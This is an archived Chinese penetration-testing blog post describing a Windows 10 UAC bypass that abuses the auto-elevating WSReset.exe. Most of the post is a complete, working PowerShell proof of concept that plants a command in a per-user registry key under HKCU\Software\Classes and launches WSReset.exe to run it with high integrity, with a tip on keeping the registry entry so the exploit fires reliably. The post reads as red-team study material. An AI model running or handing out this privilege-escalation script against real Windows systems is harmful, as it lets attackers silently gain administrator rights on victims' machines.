---
title: Win10利用应用商店WSReset.exe进行bypassuac | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/win10-wsreset-bypassuac
published_at: '2020-05-09'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- bypassuac
- 渗透测试
summary: 在我自己测试的过程中因为WSReset.exe启动过慢的情况出现了多次复现不成功，建议把powershell脚本去掉后面的清空注册表，避免WSReset运行时找不到注册表，不过记得手动清除。
license: 版权归原作者所有
content_hash: sha256:6764906e7aab83ed293658cf6713a5edcfc1f1553ab7749268c6158dc5799d8d
---

> **原文标题**：Win10利用应用商店WSReset.exe进行bypassuac | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/win10-wsreset-bypassuac>
> **发布日期**：2020-05-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Win10利用应用商店WSReset.exe进行bypassuac

在我自己测试的过程中因为WSReset.exe启动过慢的情况出现了多次复现不成功，建议把powershell脚本去掉后面的清空注册表，避免WSReset运行时找不到注册表，不过记得手动清除。

Y4er2020年5月9日2 分钟阅读

[#bypassuac](/tags/bypassuac/)[#渗透测试](/tags/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

文章目录

[环境](#环境)[复现](#复现)[参考](#参考)

遇到了win10的环境就找了下bypassuac的.

## 环境

win10 1909 18363.535 Pro

## 复现

利用微软提供的[sigcheck.exe](https://docs.microsoft.com/en-us/sysinternals/downloads/sigcheck)签名检查工具发现`C:\Windows\System32\WSReset.exe`存在`autoElevate`属性为`true`

![image.png](./images/01.webp)

使用Procmon64.exe添加过滤条件

![image.png](./images/02.webp)

没找到`HKCU\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command`

根据[微软文档](https://docs.microsoft.com/en-us/windows/win32/sysinfo/hkey-classes-root-key)可知用户特定的设置优先于默认设置，而当前用户可以写入这个值，那么可以使用powershell来实现poc。

```powershell
<#
.SYNOPSIS
Fileless UAC Bypass by Abusing Shell API

Author: Hashim Jawad of ACTIVELabs

.PARAMETER Command
Specifies the command you would like to run in high integrity context.

.EXAMPLE
Invoke-WSResetBypass -Command "C:\Windows\System32\cmd.exe /c start cmd.exe"

This will effectivly start cmd.exe in high integrity context.

.NOTES
This UAC bypass has been tested on the following:
 - Windows 10 Version 1803 OS Build 17134.590
 - Windows 10 Version 1809 OS Build 17763.316
#>

function Invoke-WSResetBypass {
      Param (
      [String]$Command = "C:\Windows\System32\cmd.exe /c start cmd.exe"
      )

      $CommandPath = "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command"
      $filePath = "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command"
      New-Item $CommandPath -Force | Out-Null
      New-ItemProperty -Path $CommandPath -Name "DelegateExecute" -Value "" -Force | Out-Null
      Set-ItemProperty -Path $CommandPath -Name "(default)" -Value $Command -Force -ErrorAction SilentlyContinue | Out-Null
      Write-Host "[+] Registry entry has been created successfully!"

      $Process = Start-Process -FilePath "C:\Windows\System32\WSReset.exe" -WindowStyle Hidden
      Write-Host "[+] Starting WSReset.exe"

      Write-Host "[+] Triggering payload.."
      Start-Sleep -Seconds 5

      if (Test-Path $filePath) {
      Remove-Item $filePath -Recurse -Force
      Write-Host "[+] Cleaning up registry entry"
      }
}
```

在我自己测试的过程中因为WSReset.exe启动过慢的情况出现了多次复现不成功，建议把powershell脚本去掉后面的清空注册表，避免WSReset运行时找不到注册表，不过记得手动清除。

![image.png](./images/03.webp)

## 参考

1. <https://www.activecyber.us/activelabs/windows-uac-bypass>
2. <https://github.com/sailay1996/UAC_Bypass_In_The_Wild>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Java 反序列化回显的多种姿势**](/posts/java-deserialization-echo/)

[下一篇 →**Java 表达式注入**](/posts/java-expression-injection/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年7月10日3 分钟阅读

## [每日一问：记一次命令注入RCE](/posts/command-inject-ctf/)

在qq群里提出了一个每日一问的活动，目的是拓展渗透实战思路，问题不限于渗透、审计、红队、逆向。这篇文章是昨天晚上临时由实战环境改的一个CTF题。

[#渗透测试](/tags/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)[#CTF](/tags/CTF/)

[→](/posts/command-inject-ctf/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年6月23日5 分钟阅读

## [渗透经验分享之文件操作漏洞拓展](/posts/pentest-idea-sharing-file/)

上文分享了注入相关的东西，注入也可以对文件进行操作，本文是对文件操作漏洞的拓展。

[#渗透测试](/tags/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)[#getshell](/tags/getshell/)

[→](/posts/pentest-idea-sharing-file/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2023年9月1日1 分钟阅读

## [devtunnel 微软的隧道工具](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

当我本地有个python起的web服务时，可以通过devtunnel转发出去。

[#devtunnel](/tags/devtunnel/)[#隧道](/tags/%E9%9A%A7%E9%81%93/)[#工具](/tags/%E5%B7%A5%E5%85%B7/)

[→](/posts/devtunnel-the-tunneling-tool-of-microsoft/)
